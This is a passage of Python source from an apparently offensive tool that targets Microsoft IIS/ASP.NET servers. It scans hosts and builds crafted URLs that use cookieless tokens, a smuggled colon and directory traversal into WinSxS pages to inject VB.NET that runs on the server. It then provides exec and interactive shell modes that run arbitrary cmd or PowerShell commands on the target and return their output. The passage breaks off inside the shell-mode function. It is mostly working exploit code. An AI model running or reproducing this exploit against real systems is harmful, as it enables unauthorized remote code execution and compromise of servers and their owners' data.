    detail: str = ""
    error: str = ""
    scanned_at: str = ""

    def to_row(self):
        return {
            "idx": self.idx,
            "target": self.target,
            "scheme": self.scheme,
            "host": self.host,
            "port": self.port,
            "verdict": self.verdict,
            "http_status": self.status or "",
            "evidence": self.evidence,
            "vector": self.vector,
            "server": self.server,
            "aspnet": self.aspnet,
            "requests": self.requests,
            "elapsed_s": "%.2f" % self.elapsed,
            "detail": self.detail[:800],
            "error": self.error[:300],
            "scanned_at": self.scanned_at,
        }


@dataclass
class Response:
    status: int = 0
    reason: str = ""
    headers: dict = field(default_factory=dict)
    body: bytes = b""
    elapsed: float = 0.0
    truncated: bool = False
    timed_out: bool = False


@dataclass
class Probe:
    """What the one benign request to / says about the asset."""

    status: int = 0
    server: str = ""
    aspnet: str = ""
    skip: str = ""
    error: str = ""
    upgraded: bool = False


# --------------------------------------------------------------------------- #
# Target list handling
# --------------------------------------------------------------------------- #

def parse_target(text):
    raw = text.strip()
    if not raw:
        return None
    explicit = "://" in raw
    candidate = raw if explicit else "http://" + raw
    try:
        parts = urlsplit(candidate)
    except ValueError as exc:
        raise ValueError("cannot parse %r: %s" % (raw, exc))
    scheme = parts.scheme.lower()
    if scheme not in ("http", "https"):
        raise ValueError("%r is not an http(s) target" % raw)
    host = parts.hostname
    if not host:
        raise ValueError("%r has no host" % raw)
    if not re.fullmatch(r"[A-Za-z0-9._:-]+", host):
        raise ValueError("%r is not a valid host" % raw)
    if not explicit and re.search(r"/\d{1,2}$", raw):
        raise ValueError("%r looks like a CIDR range; give one host[:port] per line" % raw)
    try:
        port = parts.port
    except ValueError:
        raise ValueError("%r has an invalid port" % raw)
    tls = scheme == "https"
    if port is None:
        port = 443 if tls else 80
    if not 1 <= port <= 65535:
        raise ValueError("%r has a port outside 1-65535" % raw)
    host_header = "[%s]" % host if ":" in host else host
    if (tls and port != 443) or (not tls and port != 80):
        host_header += ":%d" % port
    return Target(raw=raw, scheme=scheme, host=host, port=port, tls=tls,
                  host_header=host_header, explicit_scheme=explicit,
                  explicit_port=parts.port is not None)


def split_command(line):
    """Splits 'host:port::whoami' into the asset and the command to run.

    IPv6 literals carry '::' too, so a split only counts when everything to its
    left is a valid asset and the right side is not empty; otherwise the whole
    line stays an asset.
    """
    marker = line.find("::")
    while marker != -1:
        asset, command = line[:marker].strip(), line[marker + 2:].strip()
        if asset and command:
            try:
                parse_target(asset)
            except ValueError:
                pass
            else:
                return asset, command
        marker = line.find("::", marker + 1)
    return line, ""


def load_targets(args):
    lines = list(args.target or [])
    if args.list:
        if args.list == "-":
            lines.extend(sys.stdin.read().splitlines())
        else:
            try:
                with open(args.list, "r", encoding="utf-8-sig", errors="replace") as handle:
                    lines.extend(handle.read().splitlines())
            except OSError as exc:
                fail("asset list unreadable", "%s: %s" % (args.list, exc), "list_missing",
                     "point -l at a readable file, or use -t for a single asset", code=2)
    targets, seen, bad = [], set(), []
    duplicates = 0
    command = ""
    for line in lines:
        stripped = line.strip()
        if not stripped or stripped.startswith("#") or stripped.startswith("//"):
            continue
        stripped, inline = split_command(stripped)
        if inline and not command:
            command = inline
        try:
            target = parse_target(stripped)
        except ValueError as exc:
            bad.append(str(exc))
            continue
        if target is None:
            continue
        key = (target.host.lower(), target.port, target.tls)
        if key in seen:
            duplicates += 1
            continue
        seen.add(key)
        targets.append(target)
    return targets, bad, duplicates, command


# --------------------------------------------------------------------------- #
# Transport
# --------------------------------------------------------------------------- #

LEGACY_TLS = set()     # (host, port) pairs that refused the default handshake
LEGACY_USED = set()    # (host, port) pairs where legacy TLS was actually negotiated
_CONTEXT_CACHE = {}
_CONTEXT_LOCK = threading.Lock()


def tls_context(verify, legacy):
    key = (verify, legacy)
    with _CONTEXT_LOCK:
        cached = _CONTEXT_CACHE.get(key)
        if cached is not None:
            return cached
        context = ssl.create_default_context()
        if not verify:
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
        if legacy:
            context.minimum_version = ssl.TLSVersion.MINIMUM_SUPPORTED
            try:
                context.set_ciphers("ALL:@SECLEVEL=0")
            except ssl.SSLError:
                context.set_ciphers("ALL")
        try:
            context.set_alpn_protocols(["http/1.1"])
        except (NotImplementedError, ssl.SSLError):
            pass
        _CONTEXT_CACHE[key] = context
        return context


def connect(host, port, opts):
    if opts.proxy:
        return _connect_proxy(host, port, opts)
    return socket.create_connection((host, port), timeout=opts.connect_timeout)


def _connect_proxy(host, port, opts):
    proxy_host, proxy_port = opts.proxy
    sock = socket.create_connection((proxy_host, proxy_port), timeout=opts.connect_timeout)
    sock.settimeout(opts.connect_timeout)
    authority = "[%s]:%d" % (host, port) if ":" in host else "%s:%d" % (host, port)
    lines = ["CONNECT " + authority + " HTTP/1.1", "Host: " + authority]
    if opts.proxy_auth:
        token = base64.b64encode(opts.proxy_auth.encode("utf-8")).decode("ascii")
        lines.append("Proxy-Authorization: Basic " + token)
    request = ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1")
    try:
        sock.sendall(request)
        received = bytearray()
        while b"\r\n\r\n" not in received:
            chunk = sock.recv(4096)
            if not chunk:
                break
            received += chunk
            if len(received) > 16384:
                break
        first = bytes(received).split(b"\r\n", 1)[0]
        if b" 200" not in first:
            raise OSError("proxy refused CONNECT: " + first.decode("latin-1", "replace"))
        return sock
    except Exception:
        sock.close()
        raise


def _recv(sock, deadline, idle=None):
    remaining = deadline - time.monotonic()
    if remaining <= 0:
        raise TimeoutError("read deadline reached")
    sock.settimeout(min(remaining, idle) if idle else remaining)
    return sock.recv(65536)


def _read_exact(sock, buffer, length, deadline):
    timed_out = False
    while len(buffer) < length:
        try:
            chunk = _recv(sock, deadline)
        except (TimeoutError, socket.timeout):
            timed_out = True
            break
        if not chunk:
            break
        buffer += chunk
    return bytes(buffer[:length]), timed_out


def _read_until_close(sock, buffer, deadline, max_body, idle):
    while True:
        if len(buffer) >= max_body:
            return bytes(buffer[:max_body]), True, False
        try:
            chunk = _recv(sock, deadline, idle=idle)
        except (TimeoutError, socket.timeout):
            # No framing header: a gap in the stream is the end of the body.
            return bytes(buffer[:max_body]), False, False
        if not chunk:
            return bytes(buffer[:max_body]), False, False
        buffer += chunk


def _read_chunked(sock, buffer, deadline, max_body, idle):
    body = bytearray()
    pos = 0
    while True:
        end = buffer.find(b"\r\n", pos)
        while end < 0:
            try:
                chunk = _recv(sock, deadline, idle=idle)
            except (TimeoutError, socket.timeout):
                return bytes(body), False, True
            if not chunk:
                return bytes(body), False, False
            buffer += chunk
            end = buffer.find(b"\r\n", pos)
        try:
            size = int(bytes(buffer[pos:end]).split(b";", 1)[0].strip() or b"0", 16)
        except ValueError:
            return bytes(body), False, False
        pos = end + 2
        if size == 0:
            return bytes(body), False, False
        while len(buffer) - pos < size + 2:
            try:
                chunk = _recv(sock, deadline, idle=idle)
            except (TimeoutError, socket.timeout):
                return bytes(body) + bytes(buffer[pos:]), False, True
            if not chunk:
                return bytes(body) + bytes(buffer[pos:]), False, False
            buffer += chunk
        body += buffer[pos:pos + size]
        pos += size + 2
        if len(body) >= max_body:
            return bytes(body[:max_body]), True, False


def read_response(sock, deadline, opts):
    """Reads one response, framing on Content-Length / chunked / close instead of
    waiting for the socket timeout, which is what makes the scan fast."""
    started = time.monotonic()
    buffer = bytearray()
    head_end = -1
    while head_end < 0:
        if len(buffer) > MAX_HEAD:
            raise ValueError("response header larger than 64 KiB")
        try:
            chunk = _recv(sock, deadline)
        except (TimeoutError, socket.timeout):
            break
        if not chunk:
            break
        buffer += chunk
        head_end = buffer.find(b"\r\n\r\n")

    if head_end < 0:
        return Response(status=0, elapsed=time.monotonic() - started, timed_out=True)

    head = bytes(buffer[:head_end])
    rest = bytearray(buffer[head_end + 4:])
    lines = head.split(b"\r\n")
    status, reason = 0, ""
    match = re.match(rb"HTTP/\d(?:\.\d)?\s+(\d{3})\s*(.*)", lines[0]) if lines else None
    if match:
        status = int(match.group(1))
        reason = match.group(2).decode("latin-1", "replace")

    headers = {}
    for line in lines[1:]:
        if not line:
            continue
        name, separator, value = line.partition(b":")
        if not separator:
            continue
        key = name.strip().decode("latin-1", "replace").lower()
        text = value.strip().decode("latin-1", "replace")
        headers[key] = headers[key] + ", " + text if key in headers else text

    body = b""
    truncated = timed_out = False
    if "chunked" in headers.get("transfer-encoding", "").lower():
        body, truncated, timed_out = _read_chunked(sock, rest, deadline, opts.max_body,
                                                   opts.idle_timeout)
    elif headers.get("content-length", "").strip().isdigit():
        declared = int(headers["content-length"].strip())
        body, timed_out = _read_exact(sock, rest, min(declared, opts.max_body), deadline)
        truncated = declared > opts.max_body
    else:
        body, truncated, timed_out = _read_until_close(sock, rest, deadline, opts.max_body,
                                                       opts.idle_timeout)

    return Response(status=status, reason=reason, headers=headers, body=body,
                    elapsed=time.monotonic() - started, truncated=truncated,
                    timed_out=timed_out)


_RETRY_EXCEPTIONS = (ConnectionResetError, ConnectionAbortedError, BrokenPipeError,
                     TimeoutError, ssl.SSLEOFError, ssl.SSLZeroReturnError)


def _retryable(error):
    if isinstance(error, (ConnectionRefusedError, FileNotFoundError, socket.gaierror,
                          ssl.SSLCertVerificationError, UnicodeError)):
        return False
    if isinstance(error, ValueError):
        return False
    return isinstance(error, _RETRY_EXCEPTIONS) or isinstance(error, OSError)


def fetch(target, request, opts, limiter):
    """One request/response exchange, with bounded retries and a legacy-TLS fallback."""
    started = time.monotonic()
    deadline = started + opts.timeout
    key = (target.host, target.port)
    legacy = opts.legacy_tls or key in LEGACY_TLS
    attempt = 0
    while True:
        attempt += 1
        if limiter:
            limiter.take()
        sock = None
        try:
            sock = connect(target.host, target.port, opts)
            try:
                sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            except OSError:
                pass
            if target.tls:
                try:
                    sock = tls_context(opts.verify_tls, legacy).wrap_socket(
                        sock, server_hostname=target.host)
                except ssl.SSLCertVerificationError:
                    raise
                except ssl.SSLError:
                    if legacy or attempt > opts.retries + 1:
                        raise
                    LEGACY_TLS.add(key)
                    legacy = True
                    continue
            sock.settimeout(max(0.1, deadline - time.monotonic()))
            sock.sendall(request)
            response = read_response(sock, deadline, opts)
            if legacy:
                LEGACY_USED.add(key)
            return response
        except (OSError, ssl.SSLError, TimeoutError, ValueError) as error:
            if attempt > opts.retries or not _retryable(error) or time.monotonic() >= deadline:
                raise
            time.sleep(min(opts.retry_backoff * attempt, max(0.0, deadline - time.monotonic())))
        finally:
            if sock is not None:
                try:
                    sock.close()
                except OSError:
                    pass


# --------------------------------------------------------------------------- #
# Request construction and detection
# --------------------------------------------------------------------------- #

def path_universal(winsxs_dir, nonce, body=_UNIVERSAL_BODY, page="default.aspx"):
    """A cookieless token, a smuggled colon, then '...' traversal to a WinSxS
    VB.NET page. The injected Shared Sub New runs before ASP.NET raises its
    "leading .." error. The nonce is the value of the injected header and only
    changes the URL, so each run compiles a fresh page: the constructor runs once
    per compiled page."""
    lines = tuple(line.replace("{nonce}", nonce) for line in body)
    return (
        "/(X(A))/" + LS.join(lines + ("'",))
        + "/..." * 8 + "/Windows/WinSxS/" + winsxs_dir
        + "/" + page + "/" + "s" * 42 + "/..?" + "\\.." * 14 + "?x"
    )


def build_request(target, path, opts):
    return (
        "GET " + path + " HTTP/1.1\r\n"
        "Host: " + target.host_header + "\r\n"
        "User-Agent: " + opts.user_agent + "\r\n"
        "Accept: */*\r\n"
        "Accept-Encoding: identity\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode("ascii")


MARKER_RE = re.compile(rb"NEMESIIS-RCE:([^\s<>&\"']{1,63})")


def classify(response, nonce):
    """Returns (channel, evidence) when a marker came back."""
    found = MARKER_RE.search(response.body)
    if found:
        return "body", "NEMESIIS-RCE:" + found.group(1).decode("latin-1", "replace")
    if nonce and response.headers.get("x-nemesiis", "").strip() == nonce:
        return "header", "X-NemesIIS: " + nonce
    return None, ""


def who_sent_400(body):
    """What a 400 says about the component that sent it, when its body tells."""
    if b"Invalid URL" in body:
        return "http.sys rejects the URL before IIS sees it"
    if len(body) <= 16 and b"Bad Request" in body:
        return "bare IIS Bad Request, as the patched build answers"
    if b"maxUrlLength" in body:
        return "ASP.NET refused the URL for its length; the path is not reduced on this site"
    if b"potentially dangerous Request.Path" in body:
        return "ASP.NET found an invalid character in the path before compilation"
    if b"Runtime Error" in body:
        return "an ASP.NET application module failed on this URL"
    lowered = body.lower()
    if b"nginx" in lowered or b"tengine" in lowered:
        return "a web server in front of IIS"
    if not body:
        return "empty body, as a front end that rejects the URL before the origin"
    return None


def describe_build(version):
    """Places a file version of System.Web.dll against the December 2026 update."""
    text = "ASP.NET " + version + " (from the /a%22b.aspx error page)"
    try:
        parts = tuple(int(piece) for piece in version.split("."))
    except ValueError:
        return text + ": a build this tool does not classify"
    if len(parts) < 3:
        return text + ": a build this tool does not classify"
    parts = (parts + (0, 0, 0, 0))[:4]
    if parts[0] == 2:
        if parts >= (2, 0, 50727, 9192):
            state = "the December 2026 update for the 3.5 line is installed"
        else:
            state = ("below 2.0.50727.9192, the December 2026 build for the 3.5 line on most Windows"
                     " versions (.9077 on Server 2019, .8990 on Server 2016)")
        return text + ": " + state + "; a 3.5 site is not confirmed by this request"
    if parts[:2] == (4, 8) and parts[2] >= 9000:
        line = "4.8.1"
    elif parts[:2] == (4, 8):
        line = "4.8"
    elif parts[:2] == (4, 7):
        line = "4.7"
    elif parts[:2] == (4, 6):
        return text + ": before the December 2026 update for the 4.6.2-4.7.2 group (fixed 4.7.4152.0)"
    else:
        return text + ": a build this tool does not classify"
    if parts >= FIXED_BUILDS[line]:
        return text + ": the December 2026 update for the %s line is installed" % line
    return text + ": before the December 2026 update for the %s line" % line


# --------------------------------------------------------------------------- #
# Per-asset logic
# --------------------------------------------------------------------------- #

def pick_server(value):
    """Picks the most telling value out of a repeated Server header."""
    pieces = [piece.strip() for piece in value.split(",") if piece.strip()]
    for piece in pieces:
        low = piece.lower()
        if "iis" in low or "microsoft" in low or "asp.net" in low:
            return piece
    return pieces[0] if pieces else ""


def preflight(target, opts, limiter):
    """One benign GET / : liveness, web server banner, and http -> https upgrade."""
    probe = Probe()
    try:
        response = fetch(target, build_request(target, "/", opts), opts, limiter)
    except (OSError, ssl.SSLError, TimeoutError, ValueError) as error:
        probe.error = "%s: %s" % (type(error).__name__, error)
        return target, probe

    if response.status == 0:
        probe.error = "no HTTP answer on this endpoint"
        return target, probe

    probe.status = response.status
    probe.server = pick_server(response.headers.get("server", ""))
    probe.aspnet = response.headers.get("x-aspnet-version", "")

    if not target.tls and response.status in (301, 302, 303, 307, 308):
        location = response.headers.get("location", "").strip()
        if location.lower().startswith("https://"):
            try:
                upgraded = parse_target(location)
            except ValueError:
                upgraded = None
            if upgraded and upgraded.host.lower() == target.host.lower():
                probe.upgraded = True
                return replace(upgraded, raw=target.raw), probe

    banner = " ".join([
        probe.server, probe.aspnet,
        response.headers.get("x-powered-by", ""),
        response.headers.get("x-aspnetmvc-version", ""),
        response.headers.get("set-cookie", ""),
    ]).lower()
    if not any(hint in banner for hint in ("iis", "microsoft", "asp.net", "aspnet")):
        for name in NO_IIS_BANNERS:
            if name in probe.server.lower():
                probe.skip = "not IIS (Server: %s)" % probe.server
                break
    return target, probe


def vehicles_for(opts):
    """The (WinSxS directory, page) pairs this run sends."""
    if opts.winsxs:
        return tuple((name, opts.page) for name in opts.winsxs)
    return PROFILES[opts.profile]


def prepare(target, opts, limiter):
    """Resolve liveness and scheme. Returns (target, probe, requests_used)."""
    probe = Probe()
    requests = 0
    candidate = target
    if opts.preflight:
        candidate, probe = preflight(target, opts, limiter)
        requests += 1
        if probe.upgraded:
            # Confirm the https endpoint too: it answers with the real banner and a
            # dead 443 becomes UNREACHABLE instead of a silent miss.
            candidate, probe = preflight(candidate, opts, limiter)
            probe.upgraded = True
            requests += 1

    if probe.error and not candidate.explicit_scheme:
        other_scheme = "https" if not candidate.tls else "http"
        # An explicit port is probed again as is; a default port follows the scheme.
        if candidate.explicit_port:
            other_port = candidate.port
        else:
            other_port = 443 if other_scheme == "https" else 80
        authority = "[%s]" % candidate.host if ":" in candidate.host else candidate.host
        try:
            alternate = parse_target("%s://%s:%d/" % (other_scheme, authority, other_port))
        except ValueError:
            alternate = None
        if alternate and (alternate.tls, alternate.port) != (candidate.tls, candidate.port):
            alt_target, alt_probe = preflight(alternate, opts, limiter)
            requests += 1
            if not alt_probe.error:
                alt_probe.upgraded = False
                return replace(alt_target, raw=target.raw), alt_probe, requests
    return candidate, probe, requests


def scan_target(target, opts, index, limiter, vehicles):
    result = Result(idx=index, target=target.raw, scheme=target.scheme, host=target.host,
                    port=target.port, scanned_at=utcnow())
    started = time.monotonic()
    deadline = started + opts.max_target_time if opts.max_target_time else float("inf")
    nonce = opts.nonce or uuid.uuid4().hex[:8]
    notes = []

    try:
        current, probe, used = prepare(target, opts, limiter)
        result.requests += used
        result.server = probe.server
        result.aspnet = probe.aspnet
        result.status = probe.status

        if probe.skip:
            result.verdict = "SKIPPED"
            result.detail = probe.skip
            return result
        if probe.error:
            result.verdict = "UNREACHABLE"
            result.error = probe.error
            return result
        if probe.upgraded:
            notes.append("upgraded to https after a redirect")
        result.scheme, result.host, result.port = current.scheme, current.host, current.port

        consecutive_errors = 0
        rejects = forbidden = 0
        compiled = 0

        for winsxs_dir, page in vehicles:
            if time.monotonic() > deadline:
                notes.append("time budget reached (%gs)" % opts.max_target_time)
                break

            path = path_universal(winsxs_dir, nonce, page=page)
            request = build_request(current, path, opts)
            try:
                response = fetch(current, request, opts, limiter)
            except (OSError, ssl.SSLError, TimeoutError, ValueError) as error:
                consecutive_errors += 1
                result.error = "%s: %s" % (type(error).__name__, error)
                if consecutive_errors >= MAX_TRANSPORT_ERRORS:
                    notes.append("stopped after %d transport errors in a row" % consecutive_errors)
                    break
                continue

            result.requests += 1
            if response.status == 0:
                # A socket that never sent a status line is a transport failure, not a
                # result: without this, a black-holed host would eat the whole budget.
                consecutive_errors += 1
                result.error = "no HTTP answer for this vehicle"
                if consecutive_errors >= MAX_TRANSPORT_ERRORS:
                    notes.append("stopped after %d empty answers in a row" % consecutive_errors)
                    break
                continue
            consecutive_errors = 0
            result.status = response.status
            channel, evidence = classify(response, nonce)
            if channel:
                result.verdict = "VULNERABLE"
                result.evidence = evidence
                result.vector = winsxs_dir + "/" + page
                result.detail = "code execution confirmed over the %s channel" % channel
                if response.timed_out:
                    notes.append("body read ended at the deadline")
                break

            if response.status == 400:
                rejects += 1
                sender = who_sent_400(response.body)
                if sender and not notes:
                    notes.append("400: " + sender)
            else:
                rejects = 0
            if response.status == 403:
                forbidden += 1
            else:
                forbidden = 0

            if response.status == 500 and response.elapsed >= 0.25:
                compiled += 1
                if result.verdict != "INCONCLUSIVE":
                    notes.append("500 after %.2fs: the page compiled but the injected VB.NET did not"
                                 " run (check defaultLanguage / debug mode)" % response.elapsed)
                result.verdict = "INCONCLUSIVE"
                result.vector = winsxs_dir + "/" + page
                if compiled >= MAX_COMPILE_STREAK:
                    notes.append("stopped: %d pages in a row compiled without running the injected"
                                 " code" % compiled)
                    break
            else:
                compiled = 0
            if (response.status == 404
                    and re.search(rb"<title>(Runtime Error|Parser Error|Compilation Error)</title>",
                                  response.body)
                    and "404 with an ASP.NET error page" not in " ".join(notes)):
                notes.append("404 with an ASP.NET error page: the page exists but failed to parse"
                             " or compile")
            if opts.verbose:
                notes.append("last: %d %s, body %d B" % (response.status, response.reason,
                                                         len(response.body)))
            if rejects >= 2:
                notes.append("stopped: two 400s in a row, the remaining names would be rejected"
                             " the same way")
                break
            if forbidden >= 3:
                notes.append("stopped: three 403s in a row, a filter refuses the URL shape")
                break

        if result.verdict not in ("VULNERABLE", "INCONCLUSIVE"):
            result.verdict = "NOT_VULNERABLE"

        if (current.host, current.port) in LEGACY_USED:
            notes.append("negotiated TLS 1.0/1.1 only")

        if result.verdict == "NOT_VULNERABLE" and opts.fingerprint:
            version = runtime_build(current, opts, limiter, result)
            if version:
                notes.append(describe_build(version))

    except Exception as error:  # one bad asset must not end the run
        result.verdict = "ERROR"
        result.error = "%s: %s" % (type(error).__name__, error)
    finally:
        result.elapsed = time.monotonic() - started
        unique = []
        for note in notes:
            if note not in unique:
                unique.append(note)
        if unique:
            result.detail = "; ".join(unique)[:1000]
    return result


def runtime_build(target, opts, limiter, result):
    """The ASP.NET version that a detailed error page shows for a missing page."""
    try:
        response = fetch(target, build_request(target, "/a%22b.aspx", opts), opts, limiter)
        result.requests += 1
    except (OSError, ssl.SSLError, TimeoutError, ValueError) as error:
        result.error = result.error or "%s: %s" % (type(error).__name__, error)
        return None
    found = re.search(rb"ASP\.NET Version:\s*([\d.]+)", response.body)
    return found.group(1).decode("ascii", "replace") if found else None


# --------------------------------------------------------------------------- #
# Code execution: --exec and --shell
# --------------------------------------------------------------------------- #

MAX_URL = 3800        # IIS maxUrl defaults to 4096 bytes for the whole request line
MAX_COMMAND = 1200    # leaves room for the injected code and the traversal
MAX_PRINT_LINES = 400


def b64_loose(text):
    """Decodes base64 that may have been cut at the --max-body cap."""
    raw = bytes(text).strip()
    for trim in range(4):
        candidate = raw[: len(raw) - trim] if trim else raw
        if not candidate:
            return b""
        candidate += b"=" * (-len(candidate) % 4)
        try:
            return base64.b64decode(candidate, validate=False)
        except (binascii.Error, ValueError):
            continue
    return None


def parse_exec(response, nonce):
    """Returns (found, output, channel) for an execution payload answer.

    The body marker is the primary channel. NEMESIIS-R and CE: are written by two
    separate calls, so a page that echoes the request URL cannot fake it; several
    candidates are tried and the longest decodable one wins.
    """
    header = (response.headers.get("x-nemesiis-out") or "").strip()
    if header:
        data = b64_loose(header.encode("latin-1", "ignore"))
        if data:
            return True, data, "header"

    body = response.body
    marker = b"NEMESIIS-RCE:"
    found, best, start = False, b"", 0
    while True:
        index = body.find(marker, start)
        if index < 0:
            break
        found = True
        start = index + len(marker)
        blob = re.match(rb"[A-Za-z0-9+/=]{4,}", body[start:])
        if not blob:
            continue
        data = b64_loose(blob.group(0))
        if data is not None and len(data) > len(best):
            best = data
    if found:
        return True, best, "body"
    return False, b"", ""


def build_exec_path(winsxs_dir, nonce, command, interpreter="cmd", page="default.aspx"):
    """The marker URL plus ?c=<command>; the query value is percent-encoded."""
    body = _EXEC_BODIES.get(interpreter) or _EXEC_BODIES["cmd"]
    base = path_universal(winsxs_dir, nonce, body=body, page=page)
    return base + "&c=" + quote(command, safe="")


def decoded_exec_lines(interpreter="cmd", nonce="0123abcd"):
    """The injected VB.NET as text, for --dry-run."""
    body = _EXEC_BODIES.get(interpreter) or _EXEC_BODIES["cmd"]
    return [unquote(line.replace("{nonce}", nonce)) for line in body]


def decode_output(data):
    """Raw bytes from the host as text: UTF-8 first, then the OEM codepages."""
    for encoding in ("utf-8", "cp850", "cp437"):
        try:
            return data.decode(encoding)
        except UnicodeDecodeError:
            continue
    return data.decode("latin-1", "replace")


def show_output(ui, data, indent="  "):
    text = decode_output(data).replace("\r\n", "\n").replace("\r", "\n").rstrip("\n")
    if not text.strip():
        ui.write(ui.paint(indent + "(no output)", "90"))
        return
    lines = text.split("\n")
    for line in lines[:MAX_PRINT_LINES]:
        ui.write(indent + line)
    if len(lines) > MAX_PRINT_LINES:
        ui.write(ui.paint(indent + "... %d more lines" % (len(lines) - MAX_PRINT_LINES), "90"))


@dataclass
class Outcome:
    """What one command did on one asset."""

    command: str = ""
    ok: bool = False
    output: bytes = b""
    channel: str = ""
    status: int = 0
    vector: str = ""
    elapsed: float = 0.0
    requests: int = 0
    error: str = ""


class ExecSession:
    """One asset, one working vehicle, one command per request.

    Every request carries a fresh nonce, so the injected path is new, ASP.NET
    compiles a new page and Shared Sub New runs again. The constructor is the only
    code that executes, and it runs once per compiled page: reusing a nonce would
    replay the first command's output for ever.
    """

    def __init__(self, target, opts, limiter, ui):
        self.target = target
        self.opts = opts
        self.limiter = limiter
        self.ui = ui
        self.vehicle = None
        self.server = ""
        self.aspnet = ""
        self.requests = 0
        self.error = ""
        self.cwd = ""

    def label(self):
        return "%s://%s:%d" % (self.target.scheme, self.target.host, self.target.port)

    def resolve(self):
        """One benign GET: liveness, banner and http -> https."""
        if not self.opts.preflight:
            return True
        current, probe, used = prepare(self.target, self.opts, self.limiter)
        self.requests += used
        if probe.error:
            self.error = probe.error
            return False
        self.target = current
        self.server = probe.server
        self.aspnet = probe.aspnet
        return True

    def nonce(self):
        """Always random: --nonce belongs to scan mode, where one page is enough."""
        return uuid.uuid4().hex[:8]

    def execute(self, command):
        outcome = Outcome(command=command)
        started = time.monotonic()
        if len(command) > MAX_COMMAND:
            outcome.error = ("the command is %d characters, over the %d this payload carries:"
                             " split it into several commands" % (len(command), MAX_COMMAND))
            return outcome
        vehicles = vehicles_for(self.opts)
        if self.vehicle:
            vehicles = (self.vehicle,) + tuple(item for item in vehicles if item != self.vehicle)
        rejects = 0
        reason = ""

        for winsxs_dir, page in vehicles:
            nonce = self.nonce()
            path = build_exec_path(winsxs_dir, nonce, command, self.opts.interpreter, page)
            if len(path) > MAX_URL:
                outcome.error = ("the request URL would be %d bytes, over the %d byte default of"
                                 " IIS maxUrl: shorten the command" % (len(path), MAX_URL))
                break
            try:
                response = fetch(self.target, build_request(self.target, path, self.opts),
                                 self.opts, self.limiter)
            except (OSError, ssl.SSLError, TimeoutError, ValueError) as error:
                outcome.error = "%s: %s" % (type(error).__name__, error)
                continue
            self.requests += 1
            if response.status == 0:
                outcome.error = "no HTTP answer"
                continue

            found, data, channel = parse_exec(response, nonce)
            if found:
                self.vehicle = (winsxs_dir, page)
                outcome.ok = True
                outcome.output = data
                outcome.channel = channel
                outcome.status = response.status
                outcome.vector = winsxs_dir + "/" + page
                outcome.elapsed = time.monotonic() - started
                outcome.requests = self.requests
                if response.truncated:
                    outcome.error = "output cut at --max-body; raise it for bigger answers"
                return outcome

            outcome.status = response.status
            if response.status in (400, 403):
                rejects += 1
                reason = "%d %s" % (response.status, response.reason or "refused")
                if rejects >= 3:
                    reason = "three 400/403 in a row: the URL shape is filtered or patched"
                    break
            else:
                rejects = 0
                if response.status == 500:
                    reason = ("500: the page compiled but the injected code did not run"
                              " (defaultLanguage / debug mode)")
                elif response.status == 404:
                    reason = "404: this WinSxS component is not on the host"
                elif response.status == 200:
                    reason = "200 without output: the page served but the code did not execute"
                else:
                    reason = "%d %s" % (response.status, response.reason or "")

        outcome.elapsed = time.monotonic() - started
        outcome.requests = self.requests
        outcome.error = outcome.error or reason or "no vehicle answered with command output"
        if self.vehicle:
            # it stopped answering: rebuild the list on the next command
            self.vehicle = None
        return outcome


def wrap_command(session, command):
    """Keeps a working directory across one-shot interpreter processes."""
    if not session.cwd:
        return command
    if session.opts.interpreter == "cmd":
        return 'cd /d "%s" && %s' % (session.cwd, command)
    return "Set-Location -LiteralPath '%s'; %s" % (session.cwd, command)


def change_directory(ui, session, argument):
    if not argument:
        ui.write("  " + (session.cwd or ui.paint("(not tracked yet)", "90")))
        return
    argument = argument.strip().strip('"').strip("'")
    if session.opts.interpreter == "cmd":
        probe = 'cd /d "%s" && cd' % argument
    else:
        probe = "Set-Location -LiteralPath '%s'; (Get-Location).Path" % argument
    outcome = session.execute(probe)
    if not outcome.ok:
        ui.write("  " + ui.paint(outcome.error or "no answer", "1;31"))
        return
    text = decode_output(outcome.output).replace("\r\n", "\n").strip().split("\n")
    value = text[-1].strip() if text else ""
    # Only an absolute path is a directory: anything else is the interpreter
    # complaining, and storing it would prefix every later command with an error.
    failed = re.search(r"(?i)(cannot find|can't cd|no such file|denied|not exist|"
                       r"not recognized|invalid|specified)", value)
    absolute = re.match(r"(?i)^([a-z]:\\|\\\\|/)", value or "")
    if not value or failed or not absolute:
        ui.write("  " + ui.paint(value or "no answer", "1;33"))
        return
    session.cwd = value
    ui.write("  " + ui.paint(value, "90"))


def write_transcript(path, header, command, text):
    """Appends one command and its output, so the run is evidence later."""
    text = text.replace("\r\n", "\n").replace("\r", "\n")
    try:
        with open(path, "a", encoding="utf-8") as handle:
            handle.write("# %s %s\n$ %s\n%s\n\n" % (utcnow(), header, command, text))
    except OSError as error:
        return "cannot write %s: %s" % (path, error)
    return ""


def print_exec(ui, session, outcome, opts):
    ui.write()
    ui.write("  " + ui.paint("target   ", "90") + session.label())
    ui.write("  " + ui.paint("port     ", "90")
             + "%d (%s)" % (session.target.port, session.target.scheme))
    if outcome.vector:
        ui.write("  " + ui.paint("vehicle  ", "90") + outcome.vector)
    if outcome.status:
        ui.write("  " + ui.paint("http     ", "90")
                 + "%d%s · %s · %d request(s) · %.2fs"
                 % (outcome.status, " (output cut)" if outcome.error and outcome.ok else "",
                    outcome.channel or "-", outcome.requests, outcome.elapsed))
    ui.write()
    ui.write("  " + ui.paint("$ ", "1;31") + outcome.command)
    if outcome.ok:
        show_output(ui, outcome.output)
        if outcome.error:
            ui.write("  " + ui.paint(outcome.error, "1;33"))
    else:
        ui.write("  " + ui.paint(outcome.error or "no output", "1;31"))


def print_shell_help(ui):
    for line in (
        "each line is one request, run by the w3wp identity",
        "local commands: cd <dir>, pwd, clear, help, exit",
        "cd is tracked here and prepended to the next commands",
    ):
        ui.write("  " + ui.paint(line, "90"))


def exec_mode(target, opts, ui):
    session = ExecSession(target, opts, RateLimiter(opts.rate), ui)
    if not session.resolve():
        ui.write()
        ui.write("  " + ui.paint("unreachable " + session.label() + ": " + session.error, "1;31"))
        return 1
    outcome = session.execute(opts.command)
    print_exec(ui, session, outcome, opts)
    if opts.log and outcome.ok:
        note = write_transcript(opts.log, session.label(), outcome.command,
                                decode_output(outcome.output).rstrip("\n"))
        if note:
            ui.write("  " + ui.paint(note, "1;33"))
    return 0 if outcome.ok else 1


def shell_mode(target, opts, ui):
    session = ExecSession(target, opts, RateLimiter(opts.rate), ui)
    if not session.resolve():
